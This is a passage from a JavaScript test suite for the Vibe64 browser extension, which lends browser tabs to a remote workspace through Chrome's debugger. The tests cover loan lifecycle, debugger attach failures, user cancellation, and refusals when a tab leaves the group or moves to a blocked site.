  assert.deepEqual(await context.extension.status(), { connected: true, endsAt: ENDS_AT, tabs: 1 });
  assert.deepEqual(alarmsLeft(context.calls), ["vibe64-keepalive", "vibe64-loan-end"]);
});

test("an end that comes while the loan's group is being made leaves no alarm, keepalive or stored loan, and marks the group ended", async () => {
  const context = setup();
  const { window } = await requestPairing(context);
  await answer(context, window, "allow");
  await flush();
  const [socket] = FakeWebSocket.sockets;
  socket.open();
  const grouping = deferred();
  const group = context.chrome.tabs.group;
  context.chrome.tabs.group = async (options) => {
    await grouping.promise;
    return group(options);
  };
  const readying = socket.receive({ type: "ready", endsAt: ENDS_AT_ISO });
  await flush();
  const ending = socket.receive({ type: "end" });
  await flush();
  grouping.resolve();
  await Promise.all([readying, ending]);
  await flush();
  assert.equal(socket.closed, true);
  assert.equal(context.clock.pending(), 0, "no keepalive goes on");
  assert.deepEqual(alarmsLeft(context.calls), []);
  assert.equal(context.stored.vibe64Loan, undefined);
  assert.deepEqual([...context.groups.values()].map(({ title }) => title), ["Vibe64 (ended)"]);
  assert.equal((await context.extension.status()).connected, false);
});

test("a tab that moves to another site while the debugger attaches is refused, and the command never runs", async () => {
  const context = await lentOnShop();
  const attaching = deferred();
  context.control.hold.attach = attaching.promise;
  const running = context.extension.runCommand({ id: 1, op: "eval", params: { tabId: context.firstTab, expression: "6*7" } });
  await flush();
  assert.equal(context.calls.attach.length, 1);
  context.tabs.get(context.firstTab).url = "https://bank.example/transfer";
  attaching.resolve();
  const refused = await running;
  assert.deepEqual([refused.ok, refused.error.reason], [false, "refused-url"]);
  // Only the extension's own field probe ran (in its isolated world): the AI's script never did.
  assert.equal(context.calls.sendCommand.some(([, method, params]) => method === "Runtime.evaluate" && params.expression === "6*7"), false);

  // A slow attach on a page that stays put goes through.
  const again = deferred();
  context.tabs.get(context.firstTab).url = `${SHOP}/cart`;
  context.control.hold.attach = again.promise;
  const waiting = context.extension.runCommand({ id: 2, op: "eval", params: { tabId: context.firstTab, expression: "6*7" } });
  await flush();
  again.resolve();
  assert.equal((await waiting).value, 42);
});

test("a debugger that fails to attach fails the command, and the next command attaches again", async () => {
  const context = await lentOnShop();
  context.control.fail.attach = new Error("Another debugger is already attached to the tab.");
  const failed = await context.extension.runCommand({ id: 1, op: "screenshot", params: { tabId: context.firstTab } });
  assert.deepEqual([failed.ok, failed.error.reason], [false, "failed"]);
  assert.deepEqual(context.stored.vibe64Loan.attached, []);
  context.control.fail.attach = null;
  assert.equal((await context.extension.runCommand({ id: 2, op: "screenshot", params: { tabId: context.firstTab } })).ok, true);
  assert.equal(context.calls.attach.length, 2);
  assert.deepEqual(context.stored.vibe64Loan.attached, [context.firstTab]);
});

test("the person cancelling the debugger in Chrome's bar stops the loan; a tab's own detach does not", async () => {
  const context = await lentOnShop();
  await context.extension.runCommand({ id: 1, op: "screenshot", params: { tabId: context.firstTab } });
  await context.extension.onDebuggerDetached({ tabId: context.firstTab }, "target_closed");
  assert.equal(context.socket.closed, false);
  await context.extension.runCommand({ id: 2, op: "screenshot", params: { tabId: context.firstTab } });
  await context.extension.onDebuggerDetached({ tabId: context.firstTab }, "canceled_by_user");
  assert.equal(context.socket.closed, true);
  assert.equal(context.socket.sent.at(-1).type, "stop");
  assert.equal((await context.extension.status()).connected, false);
});

test("a workspace that refuses an outdated extension (4426) gets its reason shown in the popup", async () => {
  const context = setup();
  const { window } = await requestPairing(context);
  await answer(context, window, "allow");
  await flush();
  const [socket] = FakeWebSocket.sockets;
  socket.open();
  socket.serverClose(4426, "Download the Vibe64 browser extension again.");
  await flush();
  const status = await context.extension.status();
  assert.deepEqual([status.connected, status.pairing, status.error?.code, status.error?.message],
    [false, undefined, "outdated-extension", "Download the Vibe64 browser extension again."]);
});

test("a stop that fails on the way leaves no unhandled rejection", async () => {
  const rejections = [];
  const onRejection = (reason) => rejections.push(reason);
  process.on("unhandledRejection", onRejection);
  try {
    const closed = await lent();
    closed.chrome.storage.session.remove = async () => {
      throw new Error("storage gone");
    };
    closed.socket.serverClose(1006);
    await flush();

    const waiting = setup();
    const { window } = await requestPairing(waiting);
    await answer(waiting, window, "allow");
    await flush();
    FakeWebSocket.sockets[0].open();
    waiting.chrome.storage.session.remove = async () => {
      throw new Error("storage gone");
    };
    await waiting.clock.advance(READY_TIMEOUT_MS);
    await flush();
    await flush();
    assert.deepEqual(rejections, []);
  } finally {
    process.off("unhandledRejection", onRejection);
  }
});

test("the popup's and prompt's messages are the protocol's own message types", async () => {
  for (const type of ["pair", "status", "stop", "promptKeepalive"]) assert.equal(typeof MESSAGE_TYPES[type], "string", type);
  const { extension } = await lent();
  assert.deepEqual(await extension.onMessage({ type: MESSAGE_TYPES.status }, {}), { connected: true, endsAt: ENDS_AT, tabs: 1 });
  assert.deepEqual(await extension.onMessage({ type: MESSAGE_TYPES.promptKeepalive }, {}), { ok: true });
  assert.deepEqual(await extension.onMessage({ type: MESSAGE_TYPES.stop }, {}), { ok: true });
  assert.equal((await extension.onMessage({ type: MESSAGE_TYPES.status }, {})).connected, false);
});

test("listen() registers every listener at once, as a woken worker must before its first await", () => {
  const context = setup();
  context.extension.listen();
  assert.deepEqual(Object.keys(context.listeners).sort(), [
    "alarms.onAlarm",
    "debugger.onDetach",
    "downloads.onDeterminingFilename",
    "runtime.onMessage",
    "runtime.onMessageExternal",
    "tabs.onRemoved",
    "tabs.onUpdated",
    "windows.onRemoved"
  ]);
  for (const [name, registered] of Object.entries(context.listeners)) assert.equal(registered.length, 1, name);
});

test("navigate and cdp Page.navigate share one check: a tab outside the group, or a refused site, never moves", async () => {
  const context = await lentOnShop({ siteLists: { allow: [], block: ["bank.example"] } });
  const { extension, chrome, firstTab, tabs, calls } = context;
  const outside = await chrome.tabs.create({ url: `${SHOP}/`, active: false });
  for (const [index, params] of [
    { op: "navigate", params: { tabId: outside.id, url: `${SHOP}/a` } },
    { op: "cdp", params: { tabId: outside.id, method: "Page.navigate", params: { url: `${SHOP}/a` } } }
  ].entries()) {
    const result = await extension.runCommand({ id: `o${index}`, ...params });
    assert.deepEqual([result.ok, result.error.reason], [false, "not-in-group"], params.op);
  }
  for (const [index, params] of [
    { op: "navigate", params: { tabId: firstTab, url: "https://bank.example/" } },
    { op: "cdp", params: { tabId: firstTab, method: "Page.navigate", params: { url: "https://bank.example/" } } }
  ].entries()) {
    const result = await extension.runCommand({ id: `b${index}`, ...params });
    assert.deepEqual([result.ok, result.error.reason], [false, "blocked-site"], params.op);
  }
  assert.equal(calls.sendCommand.length, 0);
  assert.equal((await extension.runCommand({ id: "n", op: "navigate", params: { tabId: firstTab, url: `${SHOP}/next` } })).ok, true);
  assert.deepEqual([tabs.get(firstTab).url, tabs.get(firstTab).pendingUrl], [`${SHOP}/cart`, `${SHOP}/next`]);
});
